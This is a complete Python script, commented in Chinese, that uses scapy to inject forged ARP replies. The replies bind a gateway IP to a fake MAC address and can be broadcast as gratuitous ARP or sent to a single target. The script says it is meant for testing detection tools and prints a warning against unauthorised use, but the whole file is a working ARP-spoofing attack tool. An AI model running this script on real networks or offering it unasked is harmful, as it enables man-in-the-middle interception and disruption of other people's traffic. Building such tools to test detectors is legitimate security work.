#!/usr/bin/env python3
import argparse
import time
import sys
from scapy.all import sendp, Ether, ARP

def parse_args():
    parser = argparse.ArgumentParser(
        description='ARP 欺骗测试脚本 - 向网络注入伪造的网关 ARP 响应，用于测试检测工具'
    )
    
    parser.add_argument(
        '--interface', '-i',
        type=str,
        default='eth0',
        help='指定发送报文的网卡名称（如 eth0、en0）'
    )
    
    parser.add_argument(
        '--gateway-ip', '-g',
        type=str,
        default='192.168.1.1',
        help='网关 IP 地址（伪造的源 IP）'
    )
    
    parser.add_argument(
        '--fake-mac', '-f',
        type=str,
        default='00:11:22:33:44:55',
        help='伪造的 MAC 地址（冒充网关的 MAC）'
    )
    
    parser.add_argument(
        '--target-ip', '-t',
        type=str,
        default=None,
        help='目标 IP 地址（如果不指定，则发送广播 gratuitous ARP）'
    )
    
    parser.add_argument(
        '--count', '-c',
        type=int,
        default=5,
        help='发送 ARP 报文的次数（默认 5 次）'
    )
    
    parser.add_argument(
        '--interval', '-iv',
        type=float,
        default=1.0,
        help='每次发送的间隔时间（秒，默认 1.0 秒）'
    )
    
    parser.add_argument(
        '--gratuitous', '-gr',
        action='store_true',
        default=False,
        help='发送 gratuitous ARP（免费 ARP），用于欺骗整个网段（默认关闭）'
    )
    
    parser.add_argument(
        '--verbose', '-v',
        action='store_true',
        default=False,
        help='显示详细输出'
    )
    
    return parser.parse_args()

def create_arp_packet(gateway_ip, fake_mac, target_ip=None, gratuitous=True):
    ether = Ether(src=fake_mac, dst='ff:ff:ff:ff:ff:ff')
    
    if gratuitous or target_ip is None:
        arp = ARP(
            op=2,
            hwsrc=fake_mac,
            psrc=gateway_ip,
            hwdst='ff:ff:ff:ff:ff:ff',
            pdst=gateway_ip
        )
    else:
        arp = ARP(
            op=2,
            hwsrc=fake_mac,
            psrc=gateway_ip,
            hwdst='ff:ff:ff:ff:ff:ff',
            pdst=target_ip
        )
    
    return ether / arp

def send_arp_spoof(interface, gateway_ip, fake_mac, target_ip, count, interval, gratuitous, verbose):
    print("="*60)
    print("ARP 欺骗测试脚本启动")
    print("="*60)
    print(f"网卡: {interface}")
    print(f"网关 IP (伪造): {gateway_ip}")
    print(f"伪造 MAC: {fake_mac}")
    print(f"目标 IP: {target_ip if target_ip else '广播 (gratuitous ARP)'}")
    print(f"发送次数: {count}")
    print(f"发送间隔: {interval} 秒")
    print(f"Gratuitous ARP: {'是' if gratuitous else '否'}")
    print("="*60)
    print("警告: 此脚本仅用于测试目的，请勿在未授权的网络中使用!")
    print("="*60)
    
    try:
        for i in range(count):
            packet = create_arp_packet(gateway_ip, fake_mac, target_ip, gratuitous)
            
            if verbose:
                print(f"\n发送第 {i+1}/{count} 个 ARP 响应报文:")
                print(f"  源 MAC: {fake_mac}")
                print(f"  源 IP: {gateway_ip}")
                print(f"  目标 MAC: {'广播' if gratuitous or target_ip is None else '目标'}")
                print(f"  ARP 类型: {'Gratuitous ARP Response' if gratuitous else 'ARP Response'}")
                packet.show2()
            
            sendp(packet, iface=interface, verbose=0)
            print(f"[{i+1}/{count}] 已发送伪造的 ARP 响应: {gateway_ip} -> {fake_mac}")
            
            if i < count - 1:
                time.sleep(interval)
        
        print("\n" + "="*60)
        print(f"完成! 共发送 {count} 个伪造 ARP 响应报文")
        print("="*60)
        
    except KeyboardInterrupt:
        print("\n\n用户中断，停止发送")
        sys.exit(0)
    except Exception as e:
        print(f"\n错误: {e}")
        sys.exit(1)

def main():
    args = parse_args()
    
    send_arp_spoof(
        interface=args.interface,
        gateway_ip=args.gateway_ip,
        fake_mac=args.fake_mac,
        target_ip=args.target_ip,
        count=args.count,
        interval=args.interval,
        gratuitous=args.gratuitous,
        verbose=args.verbose
    )

if __name__ == '__main__':
    main()
